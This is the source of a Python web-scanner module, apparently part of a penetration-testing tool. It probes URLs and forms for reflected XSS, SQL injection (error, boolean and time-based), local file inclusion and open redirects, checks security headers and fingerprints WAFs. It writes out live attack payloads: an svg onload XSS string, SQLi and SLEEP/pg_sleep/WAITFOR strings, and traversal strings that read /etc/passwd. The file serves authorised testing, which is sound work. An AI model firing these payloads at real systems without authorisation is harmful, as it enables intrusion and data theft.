"""Passive-active web vulnerability probes for the web-app module.

Implements lightweight, high-signal detectors used in authorised
assessments:

* reflected XSS (marker injection + reflection check)
* SQL injection: error-based (DBMS error signatures), boolean-based
  (``AND 1=1``/``AND 1=2`` differential vs. baseline) and time-based blind
  (``SLEEP``/``pg_sleep``/``WAITFOR`` with repeated timing) - for query
  parameters as well as discovered form fields
* local file inclusion (``/etc/passwd`` markers)
* open redirects (Location / meta-refresh hijack check)
* missing security headers and unsafe cookie flags

Every probe returns a list of finding dicts (``type``, ``url``, ``param``,
``severity``, ``confidence``, ``evidence``) so results flow straight into
the CLI, GUI and reporting layer. Requests go through the shared
:data:`~sentinelsx.modules.web.crawler.SESSION`.
"""

from __future__ import annotations

import re
from typing import Any
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

import requests

from ...core.audit import log_event
from . import _scope, nosql_scan
from .crawler import DEFAULT_TIMEOUT, SESSION

#: Unique marker embedded in injection payloads. The prefix/suffix make the
#: reflection search exact, avoiding coincidental matches.
XSS_MARKER = "sx0xv87z"

XSS_PAYLOAD = f"<svg onload=alert({XSS_MARKER})>"

#: Payloads tried for error-based SQLi detection and the DBMS signatures.
SQLI_PAYLOADS = ("'", '"', "' OR '1'='1", "1 OR 1=1")
SQLI_SIGNATURES = (
    r"you have an error in your sql syntax",
    r"warning:.*\bmysql_",
    r"unclosed quotation mark",
    r"quoted string not properly terminated",
    r"sqlite3\.operationalerror",
    r"pg_query\(\)",
    r"ora-\d{5}",
    r"syntax error at or near",
    r"unterminated string literal",
    r"sqlite/JDBCPath.?in.?query",
    r"org\.sqlite\.jdbc",
)

#: Boolean-confirmation payloads: ``<orig><quote> AND 1=1 -- `` must produce a
#: baseline-like response while ``1=2`` differs notably.  Two contexts are
#: tried: quoted (string columns) and bare (numeric columns).
BOOLEAN_VARIANTS = ("'", "")
BOOLEAN_WINDOW = 500  # |len(response) - baseline| tolerance, in bytes

#: Time-based blind payloads: (DBMS label, suffix appended to the value).
TIME_SLEEP_PAYLOADS = (
    ("MySQL (string)", "' AND SLEEP(5) -- "),
    ("MySQL (numeric)", " AND SLEEP(5) -- "),
    ("PostgreSQL (string)", "'; SELECT pg_sleep(5) -- "),
    ("PostgreSQL (numeric)", "; SELECT pg_sleep(5) -- "),
    ("MSSQL (string)", "'; WAITFOR DELAY '0:0:5' -- "),
    ("MSSQL (numeric)", "; WAITFOR DELAY '0:0:5' -- "),
)
#: Seconds the payload sleeps; a client-measured delay above this threshold
#: counts as a hit (leave headroom for network jitter).
TIME_DELAY = 5.0
TIME_THRESHOLD = TIME_DELAY - 0.5

#: A baseline page slower than this makes timing comparisons meaningless.
_BASELINE_TIME_LIMIT = 2.0

#: Path-traversal payloads and the marker lines of ``/etc/passwd``.
LFI_PAYLOADS = (
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//etc/passwd",
)
LFI_SIGNATURES = ("root:x:0:0:", "root:$", "daemon:x:")

#: Parameters commonly used for redirects.
REDIRECT_PARAMS = ("url", "redirect", "next", "goto", "return", "returnurl", "target")

REDIRECT_PAYLOAD = "https://sentinelsx.invalid/openredirect-" + XSS_MARKER

#: Security headers expected on a hardened web application.
SECURITY_HEADERS = {
    "Content-Security-Policy": "medium",
    "Strict-Transport-Security": "low",
    "X-Content-Type-Options": "low",
    "X-Frame-Options": "medium",
    "Referrer-Policy": "low",
    "Permissions-Policy": "low",
}

#: HTTP response markers of popular WAFs (used by :func:`detect_waf`).
WAF_SIGNATURES = {
    "Cloudflare": (r"cloudflare", r"attention required", r"cf-ray"),
    "ModSecurity": (r"mod_security", r"modsecurity", r"not acceptable"),
    "Imperva/Incapsula": (r"incapsula", r"imperva", r"securestack"),
    "F5 BIG-IP": (r"big.?ip", r"f5\b", r"ts=\d+"),
    "Sucuri": (r"sucuri", r"cloudproxy"),
    "Akamai": (r"akamai", r"reference #\d+"),
    "AWS WAF": (r"aws elastic load balancer", r"awswaf"),
}

_WAF_PROBE = "?q=../../etc/passwd' OR 1=1--"

#: Body markers of vendor-agnostic JavaScript anti-bot challenge pages.
#: They are checked against the *baseline* response because such pages are
#: served on ordinary requests - knowing "automated testing will be limited"
#: is a valuable signal even when no named WAF product is fingerprinted.
_GENERIC_CHALLENGE_MARKERS: tuple[str, ...] = (
    "one moment, please",
    "just a moment",
    "checking your browser",
    "checking if the site connection is secure",
    "please wait while we verify",
    "ddos protection by",
    "verify you are human",
    "are you a robot",
    "challenge-platform",
    "jschl",
    "cf_chl",
    "browser verification",
)


def _finding(
    ftype: str,
    url: str,
    severity: str,
    confidence: str,
    evidence: str,
    param: str = "",
) -> dict[str, Any]:
    """Build a normalised finding dict."""
    return {
        "type": ftype,
        "url": url,
        "param": param,
        "severity": severity,
        "confidence": confidence,
        "evidence": evidence[:300],
    }


def _with_param(url: str, name: str, value: str) -> str:
    """Return *url* with query parameter *name* forced to *value*.

    Uses ``quote`` (not ``quote_plus``) so payloads that are already
    percent-encoded (e.g. ``..%2fetc%2fpasswd``) keep their encoding
    instead of being double-encoded to ``%252f``.
    """
    from urllib.parse import quote

    parsed = urlparse(url)
    pairs = [(k, v) for k, v in parse_qsl(parsed.query, keep_blank_values=True)]
    pairs.append((name, value))
    return urlunparse(parsed._replace(query=urlencode(pairs, quote_via=quote)))


def _query_params(url: str) -> list[tuple[str, str]]:
    """Return the query-string parameters of *url*."""
    return parse_qsl(urlparse(url).query, keep_blank_values=True)


def probe_xss(
    url: str, param: str, timeout: float = DEFAULT_TIMEOUT
) -> list[dict[str, Any]]:
    """Inject an XSS marker into *param* and look for raw reflection.

    The check is conservative: only an *unescaped* marker is reported as a
    finding (HTML-escaped output is not a reflection).
    """
    probe_url = _with_param(url, param, f"1{XSS_PAYLOAD}2")
    try:
        response = SESSION.get(probe_url, timeout=timeout, allow_redirects=True)
    except requests.RequestException as exc:
        return [_finding("request_error", url, "info", "confirmed", str(exc), param)]
    if response.text.count(XSS_PAYLOAD):
        return [
            _finding(
                "reflected_xss",
                response.url,
                "high",
                "confirmed",
                f"unescaped marker reflected via param '{param}'",
                param,
            )
        ]
    return []


def _elapsed(response: requests.Response) -> float | None:
    """Client-measured request duration, or ``None`` when unavailable."""
    elapsed = getattr(response, "elapsed", None)
    if elapsed is None:
        return None
    try:
        return float(elapsed.total_seconds())
    except Exception:  # noqa: BLE001 - FakeResponse without a timedelta
        return None


def _match_sqli_signature(body: str) -> str | None:
    """Return the first DBMS error signature present in *body* (lowercased)."""
    body = body.lower()
    for signature in SQLI_SIGNATURES:
        if re.search(signature, body):
            return signature
    return None


def _boolean_confirmed(len_true: int, len_false: int, baseline_len: int) -> bool:
    """True when ``AND 1=1`` matches the baseline but ``AND 1=2`` differs."""
    near_baseline = abs(len_true - baseline_len) <= BOOLEAN_WINDOW
    far_from_baseline = abs(len_false - baseline_len) > BOOLEAN_WINDOW
    return near_baseline and far_from_baseline


def _probe_sqli_boolean_url(
    url: str,
    param: str,
    original_value: str,
    baseline_len: int,
    timeout: float,
) -> dict[str, Any] | None:
    """Boolean-confirmation pair for a query parameter (quoted + numeric)."""
    for quote in BOOLEAN_VARIANTS:
        try:
            resp_true = SESSION.get(
                _with_param(url, param, f"{original_value}{quote} AND 1=1 -- "),
                timeout=timeout,
                allow_redirects=True,
            )
            resp_false = SESSION.get(
                _with_param(url, param, f"{original_value}{quote} AND 1=2 -- "),
                timeout=timeout,
                allow_redirects=True,
            )
        except requests.RequestException:
            return None
        if _boolean_confirmed(len(resp_true.text), len(resp_false.text), baseline_len):
            return _finding(
                "sqli_boolean_based",
                resp_false.url,
                "high",
                "possible",
                f"'{quote or 'numeric'}'-context boolean differential via param "
                f"'{param}': AND 1=1 ~baseline ({len(resp_true.text)}b) while "
                f"AND 1=2 differs ({len(resp_false.text)}b)",
                param,
            )
    return None


def _probe_sqli_time_url(
    url: str,
    param: str,
    original_value: str,
    timeout: float,
) -> dict[str, Any] | None:
    """Time-based blind confirmation for a query parameter."""
    for dbms, suffix in TIME_SLEEP_PAYLOADS:
        probe_url = _with_param(url, param, f"{original_value}{suffix}")
        try:
            first = SESSION.get(probe_url, timeout=timeout, allow_redirects=True)
        except requests.RequestException:
            return None
        delay1 = _elapsed(first)
        if delay1 is None or delay1 < TIME_THRESHOLD:
            continue
        try:
            second = SESSION.get(probe_url, timeout=timeout, allow_redirects=True)
        except requests.RequestException:
            return None
        delay2 = _elapsed(second)
        if delay2 is not None and delay2 >= TIME_THRESHOLD:
            return _finding(
                "sqli_time_based",
                second.url,
                "critical",
                "confirmed",
                f"{dbms} query delayed {delay1:.1f}s then {delay2:.1f}s via param "
                f"'{param}' (threshold {TIME_THRESHOLD:.1f}s)",
                param,
            )
    return None


def probe_sqli(
    url: str,
    param: str,
    baseline_len: int | None = None,
    baseline_elapsed: float | None = None,
    original_value: str = "",
    timeout: float = DEFAULT_TIMEOUT,
) -> list[dict[str, Any]]:
    """SQLi probes for one GET query parameter.

    Three techniques, cheapest first:

    1. error-based (DBMS error signatures) — ``confirmed``;
    2. boolean-based confirmation pair (``AND 1=1`` vs ``AND 1=2`` compared
       against the baseline length) — ``possible``;
    3. time-based blind (``SLEEP``/``pg_sleep``/``WAITFOR DELAY`` with a
       doubled measurement) — ``confirmed``.  Skipped when the baseline page
       itself responds slowly (timing would be meaningless).

    Without ``baseline_len`` only the error-based technique runs.
    """
    findings: list[dict[str, Any]] = []
    for payload in SQLI_PAYLOADS:
        probe_url = _with_param(url, param, payload)
        try:
            response = SESSION.get(probe_url, timeout=timeout, allow_redirects=True)
        except requests.RequestException as exc:
            findings.append(
                _finding("request_error", url, "info", "confirmed", str(exc), param)
            )
            return findings
        signature = _match_sqli_signature(response.text)
        if signature:
            findings.append(
                _finding(
                    "sqli_error_based",
                    response.url,
                    "critical",
                    "confirmed",
                    f"DBMS error signature matched param '{param}': {signature}",
                    param,
                )
            )
            return findings

    if baseline_len is not None:
        boolean = _probe_sqli_boolean_url(
            url, param, original_value, baseline_len, timeout
        )
        if boolean is not None:
            findings.append(boolean)
            return findings

    if baseline_elapsed is not None and baseline_elapsed < _BASELINE_TIME_LIMIT:
        timed = _probe_sqli_time_url(url, param, original_value, timeout)
        if timed is not None:
            findings.append(timed)
    return findings


def probe_lfi(
    url: str, param: str, timeout: float = DEFAULT_TIMEOUT
) -> list[dict[str, Any]]:
    """Try local-file-inclusion traversal payloads in *param*."""
    for payload in LFI_PAYLOADS:
        probe_url = _with_param(url, param, payload)
        try:
            response = SESSION.get(probe_url, timeout=timeout, allow_redirects=True)
        except requests.RequestException:
            return []
        body = response.text
        for signature in LFI_SIGNATURES:
            if signature in body:
                return [
                    _finding(
                        "lfi",
                        response.url,
                        "critical",
                        "confirmed",
                        f"'{signature}' in response via param '{param}'",
                        param,
                    )
                ]
    return []


def probe_open_redirect(
    url: str, param: str, timeout: float = DEFAULT_TIMEOUT
) -> list[dict[str, Any]]:
    """Check whether *param* is used for an unvalidated redirect."""
    probe_url = _with_param(url, param, REDIRECT_PAYLOAD)
    try:
        response = SESSION.get(probe_url, timeout=timeout, allow_redirects=False)
    except requests.RequestException:
        return []
    location = response.headers.get("Location", "")
    hit = REDIRECT_PAYLOAD in location or REDIRECT_PAYLOAD in response.text
    if hit:
        return [
            _finding(
                "open_redirect",
                probe_url,
                "medium",
                "confirmed",
                f"param '{param}' redirects to attacker marker ({location or 'meta/refresh'})",
                param,
            )
        ]
    return []


def probe_security_headers(
    response: requests.Response, url: str | None = None
) -> list[dict[str, Any]]:
    """Report missing security headers and unsafe cookie flags."""
    url = url or str(response.url)
    findings: list[dict[str, Any]] = []
    for header, severity in SECURITY_HEADERS.items():
        if header not in response.headers:
            findings.append(
                _finding(
                    "missing_security_header",
                    url,
                    severity,
                    "confirmed",
                    f"response does not set {header}",
                )
            )
    for cookie in response.cookies:
        flags: list[str] = []
        if not cookie.has_nonstandard_attr("Secure"):
            flags.append("Secure")
        if not cookie.has_nonstandard_attr("HttpOnly"):
            flags.append("HttpOnly")
        if not cookie.has_nonstandard_attr("SameSite"):
            flags.append("SameSite")
        if flags:
            findings.append(
                _finding(
                    "insecure_cookie",
                    url,
                    "low",
                    "confirmed",
                    f"cookie '{cookie.name}' missing: {', '.join(flags)}",
                )
            )
    return findings


def detect_waf(url: str, timeout: float = DEFAULT_TIMEOUT) -> dict[str, Any]:
    """Fingerprint a WAF in front of *url*.

    Sends an obviously-malicious-looking (but harmless) probe and compares
    status/headers/body against a baseline request.

    Returns:
        ``{"target", "detected", "waf", "evidence"}``.
    """
    url = _scope.validate_url(url)
    try:
        baseline = SESSION.get(url, timeout=timeout, allow_redirects=True)
        response = SESSION.get(url + _WAF_PROBE, timeout=timeout, allow_redirects=True)
    except requests.RequestException as exc:
        return {"target": url, "detected": False, "waf": None, "evidence": str(exc)}

    evidence: list[str] = []
    for name, patterns in WAF_SIGNATURES.items():
        haystack = (response.text[:8000] + str(response.headers)).lower()
        for pattern in patterns:
            if re.search(pattern, haystack, re.IGNORECASE):
                evidence.append(f"{name}: signature '{pattern}'")
                break
    if response.status_code in (403, 406, 429) and baseline.status_code in (
        200,
        301,
        302,
    ):
        evidence.append(f"probe blocked with status {response.status_code}")

    for marker in _GENERIC_CHALLENGE_MARKERS:
        if marker in baseline.text[:8000].lower():
            evidence.append(
                "Generic anti-bot challenge: baseline page contains "
                f"{marker!r} (JS challenge - automated scanning may be limited)"
            )
            break

    detected = bool(evidence)
    if detected:
        log_event(
            "operator",
            "web.waf_detect",
            f"target={url} waf={evidence[0].split(':')[0]}",
        )
    return {
        "target": url,
        "detected": detected,
        "waf": evidence[0].split(":")[0] if detected else None,
        "evidence": evidence,
    }


def scan_url(url: str, timeout: float = DEFAULT_TIMEOUT) -> dict[str, Any]:
    """Run all param-based probes against the query string of *url*.

    Fetches the baseline page first, then probes each discovered GET
    parameter with the XSS/SQLi/LFI/open-redirect checks and evaluates the
    security headers of the baseline response.
    """
    url = _scope.validate_url(url)
    findings: list[dict[str, Any]] = []
    try:
        baseline = SESSION.get(url, timeout=timeout, allow_redirects=True)
        baseline_len = len(baseline.text)
        baseline_elapsed = _elapsed(baseline)
    except requests.RequestException as exc:
        return {
            "target": url,
            "findings": [_finding("request_error", url, "info", "confirmed", str(exc))],
            "headers": [],
        }

    findings.extend(probe_security_headers(baseline, url))

    params = _query_params(url)
    if not params:
        params = [("q", "")]  # still exercise the probes with a common name

    for param, value in params:
        findings.extend(probe_xss(url, param, timeout))
        findings.extend(
            probe_sqli(
                url,
                param,
                baseline_len=baseline_len,
                baseline_elapsed=baseline_elapsed,
                original_value=value,
                timeout=timeout,
            )
        )
        findings.extend(
            nosql_scan.probe_url(url, param, baseline, baseline_elapsed, timeout)
        )
        findings.extend(probe_lfi(url, param, timeout))
        if param.lower() in REDIRECT_PARAMS:
            findings.extend(probe_open_redirect(url, param, timeout))

    findings.extend(nosql_scan.probe_json_api(url, baseline, timeout))

    findings = [f for f in findings if f["type"] != "request_error"]
    log_event(
        "operator",
        "web.scan_url",
        f"target={url} params={len(params)} findings={len(findings)}",
    )
    return {"target": url, "findings": findings, "headers": []}


def _submit_form(
    action: str, method: str, data: dict[str, str], timeout: float
) -> requests.Response | None:
    """Submit *data* to the form; ``None`` on transport failure."""
    try:
        if method == "post":
            return SESSION.post(action, data=data, timeout=timeout)
        return SESSION.get(action, params=data, timeout=timeout)
    except requests.RequestException:
        return None


def probe_xss_form(
    form: dict[str, Any], timeout: float = DEFAULT_TIMEOUT
) -> list[dict[str, Any]]:
    """Reflect the XSS marker through each discovered form field."""
    action = form.get("action") or ""
    method = (form.get("method") or "get").lower()
    findings: list[dict[str, Any]] = []
    fields = [f for f in form.get("fields", []) if f.get("name")]
    if not fields:
        return findings
    for target_field in fields:
        data = {f["name"]: "" for f in fields}
        data[target_field["name"]] = XSS_PAYLOAD
        response = _submit_form(action, method, data, timeout)
        if response is None:
            findings.append(
                _finding("request_error", action, "info", "confirmed", "submit failed")
            )
            continue
        if XSS_PAYLOAD in response.text:
            findings.append(
                _finding(
                    "reflected_xss_form",
                    str(response.url),
                    "high",
                    "confirmed",
                    f"marker reflected from form field '{target_field['name']}'",
                    target_field["name"],
                )
            )
    return [f for f in findings if f["type"] != "request_error"]


def probe_sqli_form(
    form: dict[str, Any], timeout: float = DEFAULT_TIMEOUT
) -> list[dict[str, Any]]:
    """Full SQLi probes (error / boolean / time-based) through form fields.

    An empty baseline submission provides the reference length and timing;
    each field is then exercised field-by-field, everything else left blank.
    """
    action = form.get("action") or ""
    method = (form.get("method") or "get").lower()
    findings: list[dict[str, Any]] = []
    fields = [f for f in form.get("fields", []) if f.get("name")]
    if not fields:
        return findings

    data = {f["name"]: "" for f in fields}
    baseline = _submit_form(action, method, data, timeout)
    baseline_len: int | None = None
    baseline_elapsed: float | None = None
    if baseline is not None:
        baseline_len = len(baseline.text)
        baseline_elapsed = _elapsed(baseline)

    for target_field in fields:
        name = target_field["name"]

        # 1) error-based: unhandled DBMS error surfacing in the response
        hit_error = False
        for payload in SQLI_PAYLOADS:
            data[name] = payload
            response = _submit_form(action, method, data, timeout)
            data[name] = ""
            if response is None:
                break
            signature = _match_sqli_signature(response.text)
            if signature:
                findings.append(
                    _finding(
                        "sqli_error_based",
                        str(response.url),
                        "critical",
                        "confirmed",
                        f"DBMS error signature matched form field '{name}': "
                        f"{signature}",
                        name,
                    )
                )
                hit_error = True
                break
        if hit_error:
            continue

        if baseline_len is None:
            continue

        # 2) boolean confirmation pair (quoted then numeric context)
        flagged = False
        for quote in BOOLEAN_VARIANTS:
            data[name] = f"{quote} AND 1=1 -- "
            resp_true = _submit_form(action, method, data, timeout)
            data[name] = f"{quote} AND 1=2 -- "
            resp_false = _submit_form(action, method, data, timeout)
            data[name] = ""
            if resp_true is None or resp_false is None:
                flagged = True  # transport trouble: stop this field's boolean loop
                break
            if _boolean_confirmed(
                len(resp_true.text), len(resp_false.text), baseline_len
            ):
                findings.append(
                    _finding(
                        "sqli_boolean_based",
                        str(resp_false.url),
                        "high",
                        "possible",
                        f"'{quote or 'numeric'}'-context boolean differential via "
                        f"form field '{name}': AND 1=1 ~baseline "
                        f"({len(resp_true.text)}b) while AND 1=2 differs "
                        f"({len(resp_false.text)}b)",
                        name,
                    )
                )
                flagged = True
                break
        if flagged:
            continue

        # 3) time-based blind, only when the baseline answers quickly
        if baseline_elapsed is None or baseline_elapsed >= _BASELINE_TIME_LIMIT:
            continue
        for dbms, suffix in TIME_SLEEP_PAYLOADS:
            data[name] = suffix
            first = _submit_form(action, method, data, timeout)
            delay1 = _elapsed(first) if first is not None else None
            if first is None or delay1 is None or delay1 < TIME_THRESHOLD:
                data[name] = ""
                continue
            second = _submit_form(action, method, data, timeout)
            data[name] = ""
            if second is None:
                break
            delay2 = _elapsed(second)
            if delay2 is not None and delay2 >= TIME_THRESHOLD:
                findings.append(
                    _finding(
                        "sqli_time_based",
                        str(second.url),
                        "critical",
                        "confirmed",
                        f"{dbms} query delayed {delay1:.1f}s then {delay2:.1f}s via "
                        f"form field '{name}' (threshold {TIME_THRESHOLD:.1f}s)",
                        name,
                    )
                )
            break

    return findings


def scan_form(
    form: dict[str, Any], timeout: float = DEFAULT_TIMEOUT
) -> list[dict[str, Any]]:
    """Probe a discovered form with the XSS reflection check and full SQLi.

    Submissions keep all other fields empty; each target field is exercised
    one technique at a time so evidence stays attributable.
    """
    findings = probe_xss_form(form, timeout)
    findings.extend(probe_sqli_form(form, timeout))
    findings.extend(nosql_scan.probe_form(form, timeout))
    return findings


__all__ = [
    "detect_waf",
    "probe_lfi",
    "probe_open_redirect",
    "probe_sqli",
    "probe_sqli_form",
    "probe_security_headers",
    "probe_xss",
    "probe_xss_form",
    "scan_form",
    "scan_url",
]
